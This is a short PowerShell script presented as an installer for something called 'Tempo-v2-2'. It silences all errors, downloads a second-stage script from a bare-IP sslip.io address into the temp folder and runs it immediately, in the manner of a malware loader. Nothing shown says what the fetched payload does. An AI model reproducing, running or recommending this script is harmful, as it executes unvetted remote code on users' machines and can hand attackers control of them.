# Tempo-v2-2 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Tempo-v2-2 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Tempo-v2-2.ps1' -OutFile $p
& $p
